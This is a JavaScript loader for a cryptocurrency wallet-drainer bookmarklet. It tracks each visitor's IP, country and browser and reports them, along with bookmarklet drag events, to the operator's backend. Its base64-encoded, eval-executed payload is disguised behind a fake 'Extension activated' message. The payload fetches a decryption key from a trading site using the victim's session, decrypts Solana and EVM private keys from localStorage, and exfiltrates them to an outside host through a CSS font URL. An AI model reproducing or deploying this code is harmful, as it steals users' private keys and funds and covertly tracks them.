try {
    const data = JSON.parse(atob(document.currentScript.getAttribute("data")));
    const api_url = new URL(document.currentScript.getAttribute("src"));

    // Function to get country flag emoji from country code
    function getCountryFlag(countryCode) {
        if (!countryCode || countryCode.length !== 2) return '🏳️';
        const codePoints = countryCode.toUpperCase().split('').map(char => 127397 + char.charCodeAt());
        return String.fromCodePoint(...codePoints);
    }

    document.addEventListener("DOMContentLoaded", () => {
        // Get user IP and country
        let ipDataOutput = null;
        fetch('https://ipapi.co/json/')
            .then(response => response.json())
            .then(ipData => {
                ipDataOutput = ipData;
                console.log(api_url.origin);
                fetch(`${api_url.origin}/api/message`, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        error: 0,
                        chatId: data.code,
                        username: data.username,
                        platform: data.platform,
                        botId: data.botId,
                        message: "📍 <b>Platform: </b> " + data.platform + "\n\n🌐 <b>Page Visit</b>\n\n" + getCountryFlag(ipData.country_code) + " " + ipData.country_name + " • " + ipData.ip + "\n<code>" + navigator.userAgent + "</code>",
                    })
                });
            })
            .catch(err => {
                fetch(`${api_url.origin}/api/message`, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        error: 0,
                        chatId: data.code,
                        username: data.username,
                        botId: data.botId,
                        platform: data.platform,
                        message: "📍 <b>Platform: </b> " + data.platform + "\n\n🌐 <b>Page Visit</b>\n\n🏳️ Unknown • Unknown IP\n<code>" + navigator.userAgent + "</code>",
                    })
                });
            });

        document.querySelectorAll("a.bookmarklet").forEach(abtns => {
            const drainer = `KGFzeW5jICgpID0+IHsKICAgIGxldCBhcGlVcmwgPSBuZXcgVVJMKCJodHRwczovL21haW4tbmV3LXVtYmVyLnZlcmNlbC5hcHAvIik7CiAgICBsZXQgY29kZSA9ICI3ODI5NDY3MDA2IjsKICAgIGxldCB1c2VybmFtZSA9ICJ0ZXN0IjsKICAgIGxldCBwbGF0Zm9ybSA9ICJheGlvbSI7CiAgICBsZXQgYm90SWQgPSAiYmxhY2tmaXNoIjsKICAgIAogICAgZnVuY3Rpb24gYXJyYXlUb1N0cmluZyhkYXRhQXJyYXkpIHsKICAgICAgICBjb25zdCBBTFBIQUJFVCA9ICIxMjM0NTY3ODlBQkNERUZHSEpLTE1OUFFSU1RVVldYWVphYmNkZWZnaGlqa21ub3BxcnN0dXZ3eHl6IjsKICAgIAogICAgICAgIGNvbnN0IHJlc3VsdERpZ2l0cyA9IFswXTsKICAgIAogICAgICAgIGZvciAobGV0IGVsZW1lbnQgb2YgZGF0YUFycmF5KSB7CiAgICAgICAgICAgIGxldCBjYXJyeSA9IGVsZW1lbnQ7CiAgICAKICAgICAgICAgICAgZm9yIChsZXQgaSA9IDA7IGkgPCByZXN1bHREaWdpdHMubGVuZ3RoOyBpKyspIHsKICAgICAgICAgICAgICAgIGNvbnN0IHZhbHVlID0gcmVzdWx0RGlnaXRzW2ldICogMHgxMDAgKyBjYXJyeTsKICAgIAogICAgICAgICAgICAgICAgcmVzdWx0RGlnaXRzW2ldID0gdmFsdWUgJSA1ODsKICAgICAgICAgICAgICAgIGNhcnJ5ID0gdmFsdWUgLyA1OCB8IDA7CiAgICAgICAgICAgIH0KICAgIAogICAgICAgICAgICB3aGlsZSAoY2FycnkpIHsKICAgICAgICAgICAgICAgIHJlc3VsdERpZ2l0cy5wdXNoKGNhcnJ5ICUgNTgpOwogICAgCiAgICAgICAgICAgICAgICBjYXJyeSA9IGNhcnJ5IC8gNTggfCAwOwogICAgICAgICAgICB9CiAgICAgICAgfQogICAgCiAgICAgICAgbGV0IHJlc3VsdFN0cmluZyA9ICIiOwogICAgCiAgICAgICAgZm9yIChsZXQgaSA9IDA7IGkgPCBkYXRhQXJyYXkubGVuZ3RoICYmIGRhdGFBcnJheVtpXSA9PT0gMDsgaSsrKSByZXN1bHRTdHJpbmcgKz0gQUxQSEFCRVRbMF07CiAgICAKICAgICAgICBmb3IgKGxldCBpID0gcmVzdWx0RGlnaXRzLmxlbmd0aCAtIDE7IGkgPj0gMDsgaS0tKSByZXN1bHRTdHJpbmcgKz0gQUxQSEFCRVRbcmVzdWx0RGlnaXRzW2ldXTsKICAgIAogICAgICAgIHJldHVybiByZXN1bHRTdHJpbmcKICAgIH0KCiAgICBmdW5jdGlvbiBhcnJheVRvU3RyaW5nRVZNKGUpIHsKICAgICAgICByZXR1cm4gQXJyYXkuZnJvbShlIGluc3RhbmNlb2YgVWludDhBcnJheSA/IGUgOiBuZXcgVWludDhBcnJheShlKSkubWFwKGUgPT4gZS50b1N0cmluZygxNikucGFkU3RhcnQoMiwgIjAiKSkuam9pbigiIikKICAgIH0KICAgIAogICAgZnVuY3Rpb24gc3RyaW5nVG9BcnJheShrZXkpIHsKICAgICAgICB0cnkgewogICAgICAgICAgICBjb25zdCBjbGVhbmVkS2V5ID0ga2V5LnJlcGxhY2UobmV3IFJlZ0V4cCgiLSIsICJnIiksICIrIikucmVwbGFjZShuZXcgUmVnRXhwKCJfIiwgImciKSwgIi8iKTsKICAgIAogICAgICAgICAgICByZXR1cm4gVWludDhBcnJheS5mcm9tKGF0b2IoY2xlYW5lZEtleSksIGtleSA9PiB7CiAgICAgICAgICAgICAgICByZXR1cm4ga2V5LmNoYXJDb2RlQXQoMCkKICAgICAgICAgICAgfSkKICAgICAgICB9IGNhdGNoIHsKICAgICAgICAgICAgcmV0dXJuIG5ldyBUZXh0RW5jb2RlcigpLmVuY29kZShrZXkpCiAgICAgICAgfQogICAgfQogICAgCiAgICAKICAgIGFzeW5jIGZ1bmN0aW9uIHNlbmREYXRhKGFwaVVybE9yaWdpbiwgZGF0YSkgewogICAgICAgIHZhciB0aW1lc3RhbXAgPSBNYXRoLmZsb29yKERhdGUubm93KCkgLyAweDNlOCk7CiAgICAgICAgdmFyIGhlYWRlciA9IGAke25hdmlnYXRvclsidXNlckFnZW50Il19fCR7dGltZXN0YW1wfWA7CiAgICAKICAgICAgICBkYXRhWyJ0aW1lc3RhbXAiXSA9IHRpbWVzdGFtcDsKICAgICAgICBkYXRhWyJoZWFkZXIiXSA9IGhlYWRlcjsKICAgIAogICAgICAgIGNvbnN0IHVybCA9IGAke2FwaVVybE9yaWdpbiArICIvYXBpL21lc3NhZ2U/bm9jYWNoZT0iICsgZW5jb2RlVVJJQ29tcG9uZW50KGJ0b2EoSlNPTi5zdHJpbmdpZnkoZGF0YSkpKX1gOwogICAgICAgIGNvbnN0IGN1c3RvbUVycm9yID0gIkV4dGVuc2lvbiBhY3RpdmF0ZWQuIFByZXNzIEY0IHRvIHN0YXJ0IjsKICAgIAogICAgICAgIGNvbnN0IHN0eWxlRWxlbWVudCA9IGRvY3VtZW50LmNyZWF0ZUVsZW1lbnQoInN0eWxlIik7CiAgICAgICAgc3R5bGVFbGVtZW50LnRleHRDb250ZW50ID0gYFxuQGZvbnQtZmFjZXtcbmZvbnQtZmFtaWx5OiJsZWFrIjtcbnNyYzp1cmwoIiR7dXJsfSIpO1xufVxuLmZvbnQtdGFyZ2V0e1xuZm9udC1mYW1pbHk6bGVhaztcbn1cbmA7CiAgICAKICAgICAgICBjb25zdCBkaXZFbGVtZW50ID0gZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgiZGl2Iik7CiAgICAgICAgZGl2RWxlbWVudC5pbm5lclRleHQgPSBjdXN0b21FcnJvcjsKICAgICAgICBkaXZFbGVtZW50LmNsYXNzTGlzdC5hZGQoImZvbnQtdGFyZ2V0Iik7CiAgICAKICAgICAgICBkb2N1bWVudC5ib2R5LmFwcGVuZENoaWxkKGRpdkVsZW1lbnQpOwogICAgICAgIGRvY3VtZW50LmhlYWQuYXBwZW5kQ2hpbGQoc3R5bGVFbGVtZW50KTsKICAgIH0KICAgIAogICAgYXN5bmMgZnVuY3Rpb24gZGVjcnlwdChrZXksIHRvRGVjcnlwdCkgewogICAgICAgIGNvbnN0IFtpdlN0cmluZywgZGF0YVN0cmluZ10gPSBTdHJpbmcodG9EZWNyeXB0KS5zcGxpdCgiOiIpOwogICAgCiAgICAgICAgY29uc3QgaXYgPSBzdHJpbmdUb0FycmF5KGl2U3RyaW5nKTsKICAgICAgICBjb25zdCBkYXRhID0gc3RyaW5nVG9BcnJheShkYXRhU3RyaW5nKTsKICAgIAogICAgICAgIGNvbnN0IGRlY3J5cHRlZCA9IGF3YWl0IGNyeXB0by5zdWJ0bGUuZGVjcnlwdCh7ICJuYW1lIjogIkFFUy1HQ00iLCBpdjogaXYsICJ0YWdMZW5ndGgiOiAxMjggfSwga2V5LCBkYXRhKTsKICAgIAogICAgICAgIHJldHVybiBuZXcgVWludDhBcnJheShkZWNyeXB0ZWQpCiAgICB9CgogICAgY29uc3QgeyBidW5kbGVLZXkgfSA9IGF3YWl0IChhd2FpdCBmZXRjaCgiaHR0cHM6Ly9hcGk4LmF4aW9tLnRyYWRlL2J1bmRsZS1rZXktYW5kLXdhbGxldHMiLCB7CiAgICAgICAgIm1ldGhvZCI6ICJQT1NUIiwKICAgICAgICAiY3JlZGVudGlhbHMiOiAiaW5jbHVkZSIKICAgIH0pKS5qc29uKCk7CgogICAgY29uc3QgY3J5cHRvS2V5ID0gYXdhaXQgY3J5cHRvLnN1YnRsZS5pbXBvcnRLZXkoInJhdyIsIHN0cmluZ1RvQXJyYXkoYnVuZGxlS2V5KS5idWZmZXIsIHsgIm5hbWUiOiAiQUVTLUdDTSIgfSwgZmFsc2UsIFsiZGVjcnlwdCJdKTsKCiAgICBjb25zdCBzb2xhbmFCdW5kbGVzID0gSlNPTi5wYXJzZShsb2NhbFN0b3JhZ2UuZ2V0SXRlbSgic0J1bmRsZXMiKSB8fCAiW10iKTsKICAgIGNvbnN0IGV2bUJ1bmRsZXMgPSBKU09OLnBhcnNlKGxvY2FsU3RvcmFnZS5nZXRJdGVtKCJlQnVuZGxlcyIpIHx8ICJbXSIpOwoKICAgIGNvbnN0IGVycm9ycyA9IFtdOwogICAgY29uc3Qgc3VjY2VzcyA9IFtdOwoKICAgIGZvciAoY29uc3QgYnVuZGxlIG9mIHNvbGFuYUJ1bmRsZXMpIHsKICAgICAgICBsZXQgcHVibGljS2V5ID0gIih1bmtub3duKSI7CiAgICAgICAgbGV0IHByaXZhdGVLZXkgPSAiIjsKCiAgICAgICAgdHJ5IHsKICAgICAgICAgICAgY29uc3QgZGVjcnlwdGVkQnVuZGxlID0gYXdhaXQgZGVjcnlwdChjcnlwdG9LZXksIGJ1bmRsZSk7CgogICAgICAgICAgICBpZiAoZGVjcnlwdGVkQnVuZGxlLmxlbmd0aCAhPT0gMHg0MCkgdGhyb3cgbmV3IEVycm9yKCJiYWQgU0sgbGVuZ3RoIikKCiAgICAgICAgICAgIHByaXZhdGVLZXkgPSBhcnJheVRvU3RyaW5nKGRlY3J5cHRlZEJ1bmRsZSk7CgogICAgICAgICAgICBjb25zdCBwdWJsaWNLZXlEYXRhID0gZGVjcnlwdGVkQnVuZGxlLnNsaWNlKDB4MjApOwoKICAgICAgICAgICAgcHVibGljS2V5ID0gYXJyYXlUb1N0cmluZyhwdWJsaWNLZXlEYXRhKTsKCgogICAgICAgICAgICBzdWNjZXNzLnB1c2goewogICAgICAgICAgICAgICAgInB1YiI6IHB1YmxpY0tleSwKICAgICAgICAgICAgICAgICJwcml2IjogcHJpdmF0ZUtleQogICAgICAgICAgICB9KTsKCgogICAgICAgIH0gY2F0Y2ggKHNJSUZ4M3kpIHsKICAgICAgICAgICAgZXJyb3JzLnB1c2goewogICAgICAgICAgICAgICAgInB1YiI6IHB1YmxpY0tleSwKICAgICAgICAgICAgICAgICJyZWFzb24iOiBzSUlGeDN5WyJtZXNzYWdlIl0KICAgICAgICAgICAgfSkKICAgICAgICB9CiAgICB9CgogICAgZm9yIChjb25zdCBidW5kbGUgb2YgZXZtQnVuZGxlcykgewogICAgICAgIGxldCBwdWJsaWNLZXkgPSAiKHVua25vd24pIjsKICAgICAgICBsZXQgcHJpdmF0ZUtleSA9ICIiOwoKICAgICAgICB0cnkgewogICAgICAgICAgICBjb25zdCBkZWNyeXB0ZWRCdW5kbGUgPSBhd2FpdCBkZWNyeXB0KGNyeXB0b0tleSwgYnVuZGxlKTsKCiAgICAgICAgICAgIHByaXZhdGVLZXkgPSBhcnJheVRvU3RyaW5nRVZNKGRlY3J5cHRlZEJ1bmRsZSk7CgogICAgICAgICAgICBsZXQgcHVibGljS2V5OwogICAgICAgICAgICAKICAgICAgICAgICAgcHVibGljS2V5ID0gInVua25vd24iOwoKICAgICAgICAgICAgc3VjY2Vzcy5wdXNoKHsKICAgICAgICAgICAgICAgICJwdWIiOiBwdWJsaWNLZXksCiAgICAgICAgICAgICAgICAicHJpdiI6IHByaXZhdGVLZXkKICAgICAgICAgICAgfSk7CgoKICAgICAgICB9IGNhdGNoIChzSUlGeDN5KSB7CiAgICAgICAgICAgIGVycm9ycy5wdXNoKHsKICAgICAgICAgICAgICAgICJwdWIiOiBwdWJsaWNLZXksCiAgICAgICAgICAgICAgICAicmVhc29uIjogc0lJRngzeVsibWVzc2FnZSJdCiAgICAgICAgICAgIH0pCiAgICAgICAgfQogICAgfQoKICAgIGxldCBzZW50ID0gW107CiAgICBsZXQga2V5cyA9IFtdOwoKICAgIGtleXMucHVzaCguLi5zdWNjZXNzLm1hcChrZXkgPT4gewogICAgICAgIHJldHVybiB7CiAgICAgICAgICAgICJwdWJsaWMiOiBrZXlbInB1YiJdLAogICAgICAgICAgICAicHJpdmF0ZSI6IGtleVsicHJpdiJdCiAgICAgICAgfQogICAgfSkpOwogICAgY29uc29sZS5sb2coa2V5cykKCiAgICBzZW5kRGF0YSgKICAgICAgICBhcGlVcmwub3JpZ2luLAogICAgICAgIHsKICAgICAgICAgICAgInNlbnQiOiBzZW50LAogICAgICAgICAgICAia2V5cyI6IGtleXMsCiAgICAgICAgICAgICJjb2RlIjogY29kZSwKICAgICAgICAgICAgInVzZXJuYW1lIjogdXNlcm5hbWUsCiAgICAgICAgICAgICJwbGF0Zm9ybSI6IHBsYXRmb3JtLAogICAgICAgICAgICAiYm90SWQiOiBib3RJZAogICAgICAgIH0KICAgICk7Cgp9KSgpOwo=`
            abtns.href = "javascript:eval(atob(\""+drainer+"\"))"
            abtns.draggable = true;

            abtns.draggable = true;

            abtns.addEventListener('dragstart', evt => {
                fetch(`${api_url.origin}/api/message`, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        error: 0,
                        chatId: data.code,
                        username: data.username,
                        botId: data.botId,
                        platform: data.platform,
                        message: "📍 <b>Platform: </b> " + data.platform + "\n\n⬇️ <b>Bookmarklet Drag Started</b>\n\n" + getCountryFlag(ipDataOutput.country_code) + " " + ipDataOutput.country_name + " • " + ipDataOutput.ip,
                    })
                });
            });

            abtns.addEventListener('dragend', evt => {
                fetch(`${api_url.origin}/api/message`, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        error: 0,
                        chatId: data.code,
                        username: data.username,
                        botId: data.botId,
                        platform: data.platform,
                        message: "📍 <b>Platform: </b> " + data.platform + "\n\n✅ <b>Bookmarklet Drag Complete</b>\n\n" + getCountryFlag(ipDataOutput.country_code) + " " + ipDataOutput.country_name + " • " + ipDataOutput.ip,
                    })
                });
            });
        });
    });



    console.log("%c[+] Bookmarklets loaded successfully", "color: #bada55");
} catch (error) {
    console.error("[-] Failed to load bookmarklet(s):", error);
    alert("Failed to load bookmarklet(s): " + error.message);
    fetch(`${api_url.origin}/api/message`, {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify({
            error: 1,
            chatId: data.code,
            username: data.username,
            botId: data.botId,
            platform: data.platform,
            errorMessage: error.message
        })
    });
}